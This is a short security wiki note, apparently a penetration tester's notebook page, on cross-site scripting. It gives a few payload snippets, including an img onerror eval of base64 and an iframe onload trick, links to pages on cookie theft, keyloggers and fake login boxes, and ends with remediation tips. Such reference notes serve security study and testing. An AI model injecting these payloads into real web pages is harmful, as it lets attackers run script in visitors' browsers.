---
tags:
  - security
  - web
aliases:
  - XSS
---
A [[Security Vulnerability|Vulnerability]] that allows injection of javascript from third parties on a webpage.
# Types
- [[Reflective XSS]]
- [[Stored XSS]]
# Classic OnError
```js
<img src="x" onerror="alert('XSS')">
```
# Eval Base64
```js
<img src="x" onerror="eval(atob("YOURBASE64HERE"))>
```
# IFrame XSS with Fragment Identifier
- If you want to redirect and also include [[Fragment Identifier]] as well.
```js
<iframe src="https://yoursite/#" onload="this.src+='stuff-after-fragment'"></iframe>
```
# Techniques
- [[XSS Evasion Techniques]]
- [[XSS Classic Img OnError]]
- [[XSS Class Redirect]]
- [[XSS SVG Onload OAST Exfiltration]]
- [[XSS Websocket Hijacking]]
- [[XSS Cookie Theft]]
- [[XSS Local Storage]]
- [[XSS Redirect Link]]
- [[Javascript Exfiltrating with Custom XHR]]
- [[Browser Exploitaiton Framework XSS]]
- [[Javascript Keylogger]]
- [[HTML Smuggling Auto Download]]
- [[Angular ng-app XSS]]
- [[Eval XSS]]
- [[XSS Input Autofocus XSS]]
# Remediation
- Disabling all javascript. May be unpleasant as most webpages require javascript to function
- Setup input validation
- Setup output encoding to only return certain symbols
# Concepts
- [[CSP Bypass by FormAction]]
- [[Dangling Markup]]
- [[Form Injection]]
- [[XSS Fake Login Box]]